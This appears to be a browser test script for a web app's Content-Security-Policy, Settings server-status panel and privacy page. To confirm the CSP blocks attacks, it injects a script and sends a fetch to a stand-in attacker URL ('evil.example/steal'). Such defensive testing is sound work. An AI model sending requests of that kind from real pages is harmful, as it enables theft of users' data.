/* M16 test (security section): Content-Security-Policy is present and enforced (injected script does not run, unknown hosts are
   blocked), and the server status panel in Settings reads both servers. Servers are mocked here; nothing is a live check. */
const { chromium, serve, open, check, summary, LOGO_MOCK, PRICES_MOCK } = require('./harness');
const fs = require('fs'), path = require('path'), crypto = require('crypto');
const ROOT = path.join(__dirname, '..');
const SHOTS = path.join(ROOT, 'dist', 'shots16'); fs.mkdirSync(SHOTS, { recursive: true });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const until = async (fn, ms = 6000) => { const t0 = Date.now(); while (Date.now() - t0 < ms) { if (await fn()) return true; await sleep(50); } return false; };
const J = { 'access-control-allow-origin': '*', 'content-type': 'application/json' };

(async () => {
  const html = fs.readFileSync(path.join(ROOT, 'dist', 'index.html'), 'utf8');
  console.log('Content-Security-Policy');
  const csp = (/<meta http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(html) || [])[1] || '';
  const code = (/<script>([\s\S]*?)<\/script>/.exec(html) || [])[1] || '';
  const hash = crypto.createHash('sha256').update(code, 'utf8').digest('base64');
  check('the page carries a CSP that pins its one script by hash', csp.includes("script-src 'sha256-" + hash + "'") && !/script-src[^;]*unsafe-inline/.test(csp), csp.slice(0, 120));
  check('only EVE, zKillboard and our two servers may be contacted', !/\*/.test(csp) && /connect-src 'self' https:\/\/esi\.evetech\.net https:\/\/login\.eveonline\.com https:\/\/zkillboard\.com https:\/\/r2z2\.zkillboard\.com https:\/\/north-black-ops-intel\.northblackops\.workers\.dev https:\/\/north-black-ops-relay\.northblackops\.workers\.dev;/.test(csp) && /default-src 'none'/.test(csp) && /form-action 'none'/.test(csp) && /base-uri 'none'/.test(csp));

  const { srv, url } = await serve();
  const browser = await chromium.launch();
  const MOCKS = [LOGO_MOCK, PRICES_MOCK,
    { match: /intel\.northblackops\.workers\.dev\/api\/v1\/health/, headers: J, body: { ok: true, version: '0.16.0', service: 'nbo-intelligence', now: Date.now() } },
    { match: /intel\.northblackops\.workers\.dev\/api\/v1\/summary/, headers: J, body: { ok: true, version: '0.16.0', generatedAt: Date.now() - 120000, killmails: [], collector: { r2z2: { at: Date.now() - 60000, read: 5, stored: 5 }, esiSampledAt: Date.now() - 1800000, lastError: new Date(Date.now() - 7200000).toISOString() + ' R2Z2 HTTP 429', usageToday: { day: '2026-12-14', r: 4100000, w: 2500, runs: 600, freeReads: 5000000, freeWrites: 100000 } } } },
    { match: /relay\.northblackops\.workers\.dev\/health/, headers: J, body: { ok: true, service: 'nbo-relay', version: '0.16.0' } }];
  const c = await open(browser, { mocks: MOCKS }), page = c.page;
  const viol = [];
  await page.exposeFunction('__cspHit', (d) => viol.push(d));
  await page.addInitScript(() => document.addEventListener('securitypolicyviolation', (e) => window.__cspHit(e.violatedDirective + ' ' + (e.blockedURI || ''))));
  await page.goto(url + '?setup', { waitUntil: 'load' }); await page.waitForFunction(() => window.__nbo); await sleep(300); /* 0.17.7: Server status is for the page Admin (or ?setup) */
  check('the page itself runs under its CSP with no violations', viol.length === 0, viol.join(' | '));
  await page.evaluate(() => { const s = document.createElement('script'); s.textContent = 'window.__pwned = 1'; document.body.append(s); });
  await sleep(100);
  check('an injected script does not run', (await page.evaluate(() => window.__pwned)) === undefined && viol.some((v) => /script-src/.test(v)), viol.join(' | '));
  const blocked = await page.evaluate(async () => { try { await fetch('https://evil.example/steal?t=1'); return 'sent'; } catch (e) { return 'blocked'; } });
  await until(async () => viol.some((v) => /connect-src/.test(v)), 2000);
  check('the page cannot send anything to an unknown host', blocked === 'blocked' && viol.some((v) => /connect-src/.test(v) && /evil\.example/.test(v)), blocked);

  console.log('Server status (Settings)');
  viol.length = 0;
  await page.click('[data-tool="settings"] .tb');
  await until(() => page.evaluate(() => /HUNTERS relay/.test(document.getElementById('stBox').textContent)));
  const st = await page.textContent('#stBox');
  check('Settings shows both servers with their versions', /Intel server\s*OK · v0\.16\.0/.test(st) && /HUNTERS relay\s*OK · v0\.16\.0/.test(st), st.slice(0, 200));
  check('collector times, last error (with its age) and today\'s database use against the free plan', /Kill feed\s*last read 1 min ago/.test(st) && /Collector error\s*2 h ago \(fixed since: the feed read after it\): R2Z2 HTTP 429/.test(st) && /Database reads today \(UTC\)\s*4,100,000 of 5,000,000 \(82\.0%\)/.test(st) && /Database writes today \(UTC\)\s*2,500 of 100,000/.test(st), st);
  const errCase = async (le, readAgo) => page.evaluate(([le, ra]) => { const c = __nbo.status.ST.sum.j.collector; c.lastError = le; c.r2z2.at = Date.now() - ra; __nbo.status.render(); return document.getElementById('stBox').textContent; }, [le, readAgo]);
  check('an error with no time (from an old server version) is not shown', /Collector error\s*none in the last 24 h/.test(await errCase('D1_ERROR: daily row read limit', 60000)));
  check('an error older than 24 h is not shown', /Collector error\s*none in the last 24 h/.test(await errCase(new Date(Date.now() - 2 * 86400000).toISOString() + ' D1_ERROR: limit', 60000)));
  check('a current error (no feed read since) shows as a problem', /Collector error\s*5 min ago: D1_ERROR: limit/.test(await errCase(new Date(Date.now() - 300000).toISOString() + ' D1_ERROR: limit', 3600000)) && await page.$eval('#stBox', (b) => !![...b.querySelectorAll('.bad')].find((x) => /Collector error/.test(x.parentNode.textContent + x.textContent))));
  check('82% of the read allowance is flagged red', await page.evaluate(() => [...document.querySelectorAll('#stBox .str')].some((r) => r.classList.contains('bad') && /reads today/.test(r.textContent))));
  const asks = () => c.log.mocked.filter((u) => /\/health|\/summary/.test(u)).length;
  const n0 = asks(); await page.click('[data-tool="settings"] .tb'); await sleep(150); await page.click('[data-tool="settings"] .tb'); await sleep(300);
  check('reopening Settings within a minute does not ask the servers again', asks() === n0, String(asks() - n0));
  await page.click('#stWrap summary'); await page.click('#stCheck'); await until(() => page.evaluate(() => !document.getElementById('stCheck').disabled));
  check('"Check now" asks again', asks() > n0);
  await page.screenshot({ path: path.join(SHOTS, 'status.jpg'), type: 'jpeg', quality: 80 });
  check('no CSP violations while using the panel', viol.length === 0, viol.join(' | '));
  check('no unexpected requests', !c.log.external.length, c.log.external.join(' | '));
  await c.ctx.close();

  const c2 = await open(browser, { mocks: [LOGO_MOCK, PRICES_MOCK, { match: /workers\.dev/, status: 503, headers: J, body: { error: 'down' } }] }), p2 = c2.page;
  await p2.goto(url + '?setup', { waitUntil: 'load' }); await p2.waitForFunction(() => window.__nbo);
  await p2.click('[data-tool="settings"] .tb');
  await until(() => p2.evaluate(() => /HUNTERS relay/.test(document.getElementById('stBox').textContent)));
  check('a server that is down is shown as "not reachable (HTTP 503)"', /Intel server\s*not reachable \(HTTP 503\)/.test(await p2.textContent('#stBox')) && /HUNTERS relay\s*not reachable \(HTTP 503\)/.test(await p2.textContent('#stBox')));
  await c2.ctx.close();

  console.log('About and privacy (v0.16.2)');
  for (const [label, viewport] of [['laptop', { width: 1280, height: 800 }], ['phone', { width: 390, height: 780 }]]) {
    const c3 = await open(browser, { viewport, mocks: MOCKS }), p3 = c3.page;
    await p3.goto(url, { waitUntil: 'load' }); await p3.waitForFunction(() => window.__nbo); await sleep(300);
    if (label === 'phone') await p3.click('[data-tool="settings"] .tb'); await p3.click(label === 'phone' ? '#win-settings [data-about]' : '#foot [data-about]');
    check(label + ': the footer (on a phone: Settings) opens the privacy page', await p3.isVisible('#about'));
    const t = await p3.textContent('#aboutBody');
    check(label + ': it covers sharing, FC/Admin, HIDDEN and its audited override, OFF, and what is kept', /Sharing is ON from your first login until you switch it OFF/.test(t) && /FC and Admin see everyone/.test(t) && /See hidden pilots/.test(t) && /audit trail/.test(t) && /You are not told on screen/.test(t) && /Closing the page does not switch it off/.test(t) && /memory only, never on disk/.test(t) && /last 200 admin actions/.test(t) && /7 days/.test(t) && /14 days/.test(t));
    const box = await p3.evaluate(() => { const b = document.getElementById('aboutBody'), d = b.parentElement.getBoundingClientRect(); return { wide: b.scrollWidth - b.clientWidth, l: d.left, r: d.right, w: innerWidth, scrolls: b.scrollHeight > b.clientHeight }; });
    check(label + ': it fits the screen and scrolls', box.wide <= 1 && box.l >= 0 && box.r <= box.w && box.scrolls, JSON.stringify(box));
    await p3.screenshot({ path: path.join(SHOTS, 'about-' + label + '.jpg'), type: 'jpeg', quality: 80 });
    await p3.keyboard.press('Escape');
    check(label + ': Esc closes it', await p3.isHidden('#about'));
    await p3.click('#acctBtn'); await p3.click('#acct [data-about]');
    check(label + ': it opens from the login box', await p3.isVisible('#about'));
    await p3.click('#aboutX');
    check(label + ': "Close" shuts it', await p3.isHidden('#about'));
    check(label + ': no errors', !c3.log.errors.filter((e) => !/Failed to load resource/.test(e)).length, c3.log.errors.join(' | '));
    await c3.ctx.close();
  }
  await browser.close(); srv.close();
  process.exit(summary() ? 0 : 1);
})().catch((e) => { console.error(e); process.exit(1); });
